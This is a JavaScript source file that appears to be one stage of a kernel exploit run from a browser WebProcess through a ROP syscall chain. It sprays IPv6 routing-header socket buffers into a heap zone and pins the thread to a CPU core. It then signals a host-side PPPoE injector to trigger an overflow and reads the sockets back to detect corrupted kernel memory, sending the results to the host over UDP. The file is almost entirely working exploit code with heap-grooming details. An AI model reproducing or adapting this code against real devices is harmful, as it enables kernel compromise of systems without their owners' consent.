// N1 phase-2 read-back: spray 254-zone RTHDR victims, signal the host to fire the
// overflow mid-run, then getsockopt each socket back to find the one the overflow
// smeared. All in ONE run because the sockets die on a guide reload.
//
// Sequence (single ROP call-list):
//   1. spray SPRAY_N AF_INET6 socks, each setsockopt(IPV6_RTHDR, 152B) filled with
//      a distinctive 0xA1 sentinel -> a 254-zone RTHDR sub-buffer + its 0xd0 pktopts
//      container (both land in the 254-zone).
//   2. in-ROP UDP sendto(10.64.0.1:SIGNAL_PORT, 1B) -> tells the host injector to fire.
//   3. nanosleep(SLEEP_NS) -> covers the host's set-magic + overflow latency.
//   4. getsockopt(IPV6_RTHDR) each sock -> the kernel copies the (possibly smeared)
//      sub-buffer back out; poc_main compares to the 0xA1 pattern.
//
// SAFE vs PANIC: a hit on an RTHDR sub-buffer only changes its bytes -> getsockopt
// reads it back cleanly (shows the 03 04 c0 23 / ff 7f ff ff smear = a confirmed hit
// + first OOB-ish read). A hit on a *container* smears its +0x70 pointer -> getsockopt
// derefs garbage -> panic. Both are 254-zone, so ~50/50; a panic still tells us the
// overflow reached our zone. (Clean low-dword pointer-completion is the next step.)
//
// Host side: run the injector in UDP-trigger mode so it fires inside the nanosleep:
//   sudo python3 pppoe/leak.py --inject --wait-udp 9999 --m-tail 60 --leak-buf1 0x7f
// (serve_ppp.sh PHASE=2 launches this for you.) AF_INET6(28)/SOCK_DGRAM(2) are core.js globals.

const SPRAY_N = 28;
// AF_INET, AF_INET6, SOCK_DGRAM are core.js chain globals.
const IPPROTO_IPV6 = 41;
const IPV6_RTHDR = 51;    // 0x33 -> pktopts+0x70
const SYS_SOCKET = 0x61;
const SYS_SETSOCKOPT = 0x69;
const SYS_GETSOCKOPT = 0x76;
const SYS_SENDTO = 0x85;
const SYS_NANOSLEEP = 0xf0;
const SYS_CPUSET_SETAFFINITY = 0x1e8;
const CPU_LEVEL_WHICH = 3, CPU_WHICH_TID = 1, CPUSET_SIZE = 0x10;
const PIN_CORE = 4; // WebProcess cpuset is restricted to cores 4/5 (core 0 -> EINVAL, pin=-1);
                    // the netisr Nak buffer must be groomed onto this same core for adjacency.
const RTHDR_LEN = 152;   // ip6r_len=18 -> 254-zone
const SENTINEL = 0xa1;
const OUTCAP = 0x60;     // read-back window per socket (header + plenty of data)
const SIGNAL_PORT = 9999;
const SLEEP_NS = 4000000000; // 4s — covers the host's --pin spam + set-magic + overflow

let st = null;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function build_sockaddr_in(ip4, port) {
  const sa = malloc(16);
  for (let i = 0; i < 16; i++) write8(sa + i, 0);
  write8(sa + 0, 16);        // sin_len
  write8(sa + 1, AF_INET);   // sin_family
  write8(sa + 2, (port >> 8) & 0xff); // sin_port (big-endian)
  write8(sa + 3, port & 0xff);
  for (let i = 0; i < 4; i++) write8(sa + 4 + i, ip4[i]); // sin_addr
  return sa;
}

function poc_run() {
  const backing = native_context.stage.backing;

  const rthdr = malloc(RTHDR_LEN);
  for (let i = 0; i < RTHDR_LEN; i++) write8(rthdr + i, SENTINEL);
  write8(rthdr + 0, 0);  // ip6r_nxt
  write8(rthdr + 1, 18); // ip6r_len -> 254-zone, read-back = 152B
  write8(rthdr + 2, 0);  // ip6r_type
  write8(rthdr + 3, 9);  // ip6r_segleft = len/2

  const sa = build_sockaddr_in([10, 64, 0, 1], SIGNAL_PORT); // PPP_LOCAL
  const sigbuf = malloc(1); write8(sigbuf, 0x4e); // 'N' = signal (1 byte)
  const markbuf = malloc(1); write8(markbuf, 0x52); // 'R' = read-back loop reached (1 byte)
  const ts = malloc(0x10); write64(ts + 0, Math.floor(SLEEP_NS / 1e9)); write64(ts + 8, SLEEP_NS % 1000000000);

  // One contiguous read-back region (slot m at bigbuf + m*OUTCAP) so we can ship it
  // to the host over UDP in a couple of packets — the HTTP beacons die with the link
  // after the overflow, so UDP (sent inline in the ROP, right after read-back) is the
  // reliable result channel.
  const bigbuf = malloc(SPRAY_N * OUTCAP);
  for (let i = 0; i < SPRAY_N * OUTCAP; i++) write8(bigbuf + i, 0);
  const outLen = [];
  for (let m = 0; m < SPRAY_N; m++) { const l = malloc(4); write32(l, OUTCAP); outLen.push(l); }

  // Pin the syscall thread to CPU0 so our victim mallocs share the same per-CPU
  // UMA magazine the netisr Nak buffer uses (leak.py --pin keeps netisr on CPU0).
  const mask = malloc(CPUSET_SIZE); write64(mask, 0n); write64(mask + 8, 0n);
  write8(mask + (PIN_CORE >> 3), 1 << (PIN_CORE & 7));

  const seq = [];
  const re = (c) => { seq.push(c); return seq.length; };
  const skSlot = [], getSlot = [];
  const pinSlot = re(poc_syscall(SYS_CPUSET_SETAFFINITY, [CPU_LEVEL_WHICH, CPU_WHICH_TID, -1, CPUSET_SIZE, mask]));

  // 1. spray: socket + setsockopt(RTHDR); each socket fd -> its own setsockopt + getsockopt
  const setCalls = [], getCalls = [];
  const skCalls = [];
  for (let m = 0; m < SPRAY_N; m++) {
    const s = poc_syscall(SYS_SOCKET, [AF_INET6, SOCK_DGRAM, 0]);
    const set = poc_syscall(SYS_SETSOCKOPT, [0, IPPROTO_IPV6, IPV6_RTHDR, rthdr, RTHDR_LEN]);
    const get = poc_syscall(SYS_GETSOCKOPT, [0, IPPROTO_IPV6, IPV6_RTHDR, bigbuf + m * OUTCAP, outLen[m]]);
    s.forward = [{ to: set, arg: 0 }, { to: get, arg: 0 }];
    skCalls.push(s); setCalls.push(set); getCalls.push(get);
  }
  for (let m = 0; m < SPRAY_N; m++) { skSlot.push(re(skCalls[m])); re(setCalls[m]); }

  // 2. signal socket (one UDP sock): step 3 fires the signal, step 5 ships the
  //    read-back region back over the same socket.
  const sig = poc_syscall(SYS_SOCKET, [AF_INET, SOCK_DGRAM, 0]);
  const snd = poc_syscall(SYS_SENDTO, [0, sigbuf, 1, 0, sa, 16]);
  const total = SPRAY_N * OUTCAP;
  const CHUNK = Math.floor(1400 / OUTCAP) * OUTCAP; // OUTCAP-aligned, under the PPPoE MTU
  const sendCalls = [];
  for (let off = 0; off < total; off += CHUNK) {
    const len = Math.min(CHUNK, total - off);
    sendCalls.push(poc_syscall(SYS_SENDTO, [0, bigbuf + off, len, 0, sa, 16]));
  }
  // marker: 1-byte UDP sent AFTER the sleep, BEFORE the read-back loop, so the host
  // can tell whether the chain survived to read-back (marker arrives) vs died earlier.
  const mark = poc_syscall(SYS_SENDTO, [0, markbuf, 1, 0, sa, 16]);
  sig.forward = [{ to: snd, arg: 0 }, { to: mark, arg: 0 }].concat(sendCalls.map((c) => ({ to: c, arg: 0 })));
  const sigSlot = re(sig); const sndSlot = re(snd);

  // 3. fire the signal -> host injects the overflow during the sleep
  // 4. wait for the overflow to land
  const napSlot = re(poc_syscall(SYS_NANOSLEEP, [ts, 0]));

  // 4b. tell the host we reached the read-back phase (link still alive here)
  const markSlot = re(mark);

  // 5. read back every socket (fd already forwarded above)
  for (let m = 0; m < SPRAY_N; m++) getSlot.push(re(getCalls[m]));

  // 6. ship the whole read-back region to the host over UDP, before the link dies
  const sendSlot = sendCalls.map((c) => re(c));

  st = {
    sendSlot, total, chunk: CHUNK,
    backing, skSlot, getSlot, sigSlot, sndSlot, napSlot, pinSlot,
    bigOff: bigbuf - backing, lenOff: outLen.map((l) => l - backing),
  };
  return seq;
}

function poc_main() {
  if (!st) { beacon('N1RB', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const u8 = (o) => stage_view.getUint8(o);
  const u32 = (o) => stage_view.getInt32(o, true);

  // Log to the on-screen #console (survives link death — screenshot it) AND beacon.
  const say = (m) => { log('N1RB ' + m); };

  const sends = st.sendSlot.map((s) => slot(s)).join(',');
  say(`pin=${slot(st.pinSlot)} sig=${slot(st.sndSlot)} nap=${slot(st.napSlot)} mark=${slot(st.markSlot)} udp=[${sends}]`);

  let hits = 0, firstHit = -1, firstSmear = -1;
  for (let m = 0; m < st.skSlot.length; m++) {
    const ret = slot(st.getSlot[m]);
    const len = u32(st.lenOff[m]);
    const base = st.bigOff + m * OUTCAP;
    let changed = false, sig = false;
    for (let i = 4; i < Math.min(len, OUTCAP); i++) {
      const b = u8(base + i);
      if (b !== SENTINEL) changed = true;
      if (b === 0x03 && u8(base + i + 1) === 0x04 && u8(base + i + 2) === 0xc0 && u8(base + i + 3) === 0x23) sig = true;
    }
    if (ret !== 0 || len !== OUTCAP || changed) {
      hits++;
      if (firstHit < 0) firstHit = m;
      if (sig && firstSmear < 0) firstSmear = m;
    }
  }

  const show = firstSmear >= 0 ? firstSmear : firstHit;
  say(`hits=${hits}/${st.skSlot.length} firstHit=${firstHit} firstSmear=${firstSmear}`);
  if (show >= 0) {
    let hex = '';
    for (let i = 0; i < Math.min(OUTCAP, 0x40); i++) hex += u8(st.bigOff + show * OUTCAP + i).toString(16).padStart(2, '0');
    say(`bytes[${show}]=${hex}`);
  }
  say(`VERDICT ${hits > 0 ? 'OVERFLOW HIT OUR 254-ZONE (read-back shows the smear)' : 'no change — overflow missed our victims this run'}`);
}
